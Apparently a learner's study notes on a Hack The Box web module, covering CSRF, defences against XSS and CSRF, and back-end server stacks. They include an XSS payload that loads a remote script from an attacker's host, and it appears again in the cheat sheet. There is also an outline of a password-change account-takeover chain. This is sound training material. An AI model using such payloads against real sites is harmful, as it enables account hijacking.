Part 5 of HTB **Introduction to Web Applications**, sections 10–11: **Cross-Site Request Forgery (CSRF)**, the last front-end vulnerability, and then the first back-end section, **Back End Servers**. The lab answer is hidden.

## 1. CSRF: making the victim's browser act for you

**CSRF** tricks a logged-in user's browser into sending a request they never meant to send. The server sees a valid request with a valid session cookie, so it just does it. The attacker never needs the victim's password or cookie. They borrow the victim's **logged-in session**.

### Why it works

Browsers **automatically attach cookies** to every request sent to a site, no matter which page started the request. So if I'm logged in to `bank.com` and some other page makes my browser send a request to `bank.com/transfer`, my session cookie goes along with it.

HTB's analogy fits: it's like someone slipping a form in front of you while you're signed in, and you sign it without reading.

### The module's example: changing the victim's password

1. The attacker writes a **JavaScript payload** that calls the app's "change password" API with a password the attacker picks.
2. They plant it somewhere the victim will see it, like a **malicious comment** on a vulnerable page (stored XSS from Part 4).
3. The victim opens the page. The script runs **in their logged-in session** and changes their password.
4. The attacker logs in with the new password and **owns the account**.

Instead of pasting a long payload into the page, the attacker can load it from their own server:

```html
"><script src=//www.example.com/exploit.js></script>
```

- `">` breaks out of the attribute the input lands in (same habit as Part 4).
- `<script src=...>` loads a remote JavaScript file. The attacker can change `exploit.js` whenever they like without re-injecting anything.

Note that this payload uses `<script>`. That only works when the input is rendered by the **server** into the page (reflected or stored XSS). Through `innerHTML` it wouldn't run, as Part 4 showed.

**Targeting admins** is where it gets serious. An admin's session can reach sensitive functions (user management, file uploads, settings), and some of those can lead to control of the **back-end server** itself.

### Honest note: CSRF vs XSS

The module groups CSRF with "unfiltered input", and its example runs through XSS. That's a valid attack, but it blurs two different ideas:

- **Classic CSRF** comes from **another site**. The attacker's page (say `evil.com`) contains a hidden form or image that sends a request to `bank.com`. No injection into the target site is needed at all. The real bug is that the server **trusts any request carrying a valid cookie**.
- **XSS-powered requests** run **inside the target site**. Because the script is on the same origin, it can read the page and grab the anti-CSRF token, so **CSRF tokens don't stop it**. Once you have XSS, CSRF defences mostly stop mattering.

So: CSRF defences stop cross-site requests, and only fixing the XSS stops the second kind.

## 2. Preventing HTML injection, XSS and CSRF

### Two controls on input

| Control | What it means (my words) |
|---|---|
| **Sanitisation** | Strip or neutralise special characters before storing or showing input |
| **Validation** | Check input matches the expected format, e.g. an email field actually contains an email |

Do both on the **back end** (front-end checks can be skipped) and also on the **front end** for input that never reaches the server, like the `innerHTML` name page from Part 4.

**Sanitise output too.** If something nasty gets past every input filter, encoding it on display still stops it running. That's the defence-in-depth idea.

A **Web Application Firewall (WAF)** can block common injection attempts automatically, but WAFs can be bypassed (encoding tricks, odd payload shapes). Treat it as a safety net, not a substitute for writing safe code.

### Defences specific to CSRF

| Defence | How it helps |
|---|---|
| **Anti-CSRF token** | The server puts a random, secret token in each form and rejects requests without it. Another site can't read the token, so it can't forge the request |
| **`SameSite` cookies** | `SameSite=Strict` never sends the cookie on cross-site requests. `Lax` only sends it on top-level navigations (clicking a link), not on hidden forms or scripts |
| **Re-authentication** | Ask for the current password before changing the password or email. A forged request doesn't know it |

The module's point, which I agree with: these are **extra layers**. Apps have to be secure by design, because each layer can be bypassed in the right conditions. The [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) goes into much more detail.

**Honest note:** the module says modern browsers "block the automatic execution of JavaScript" to defend against XSS. That's overstated. Browsers used to have **XSS auditors** that tried to block reflected XSS, but Chrome removed its auditor in 2019 because it was easy to bypass and caused its own problems. Today the browser-side defences are things the **site** has to turn on, like **CSP** and **HttpOnly** cookies (Part 4). What browsers *have* changed is cookies: Chrome now treats cookies with no `SameSite` setting as `Lax` by default, which killed a lot of classic CSRF on its own.

## 3. Back End Servers

That's the front end done. Now the module moves to the server side.

A **back-end server** is the **hardware and operating system** that hosts everything needed to run the web app. In the layered model it sits in the **data access layer**. It runs on **Linux or Windows**, and it holds the other three back-end components:

| Component | Job | Common examples |
|---|---|---|
| **Web server** | Receives HTTP requests and sends responses | Apache, NGINX, IIS |
| **Web application (framework)** | The code that decides what to do with a request | PHP, C#, Java |
| **Database** | Stores the data | MySQL, MS SQL, Oracle |

It can also run **hypervisors**, **containers** (Docker, from Linux Fundamentals) and **WAFs**.

### Stacks

Certain combinations are so common they have names:

| Stack | OS | Web server | Database | Language |
|---|---|---|---|---|
| **LAMP** | Linux | Apache | MySQL | PHP |
| **WAMP** | Windows | Apache | MySQL | PHP |
| **WINS** | Windows | IIS | SQL Server | .NET |
| **MAMP** | macOS | Apache | MySQL | PHP |
| **XAMPP** | Cross-platform | Apache | MySQL | PHP / Perl |

The letters spell out the parts, so once you know the pattern you can decode new ones. Other well-known stacks are **MEAN** and **MERN** (MongoDB, Express, Angular or React, Node.js), where the back end is JavaScript too.

**Security angle:** identifying the stack is one of the first steps of a web test. Response headers (`Server: Apache/2.4.29`), file extensions (`.php`, `.aspx`), cookie names (`PHPSESSID`, `ASP.NET_SessionId`), error pages and Wappalyzer all give it away. The stack tells you **which attacks to try** (SQL injection payloads differ between MySQL and MS SQL) and **which versions to look up for CVEs**. It also tells you the OS, so you know whether to reach for Linux or Windows commands once you get code execution.

### Hardware

The hardware decides how **stable and responsive** the app is. Big apps spread the load across **many back-end servers** working together, or run on **cloud hosting and data centres** using virtual hosts, instead of one physical box. That's the architecture idea from Part 1: more servers means more resilience, but also more pieces to secure.

### The lab question (no answer)

- **Which OS is WAMP used with?** Decode the acronym the same way as LAMP. Each letter is one component, and the first letter is always the operating system.

## Cheat sheet

```text
CSRF = victim's browser sends a forged request with their real cookie
Classic CSRF comes from another site · XSS-driven requests come from the same site (beat tokens)
"><script src=//attacker/exploit.js></script> → remote payload (server-rendered injection only)
Defences: anti-CSRF tokens · SameSite=Strict/Lax · re-enter password for sensitive changes
Sanitisation = neutralise characters · Validation = check the format · do both, front and back
WAF = safety net, bypassable. Secure code first.
Back-end server = hardware + OS (Linux/Windows) hosting web server + app + database
LAMP · WAMP · WINS · MAMP · XAMPP · MEAN/MERN → first letter is the OS (or the DB for MEAN)
Fingerprint the stack: Server header, .php/.aspx, PHPSESSID, error pages, Wappalyzer
```

*Introduction to Web Applications: about 65% done. Next: web servers, databases and frameworks in more detail.*

— Tides
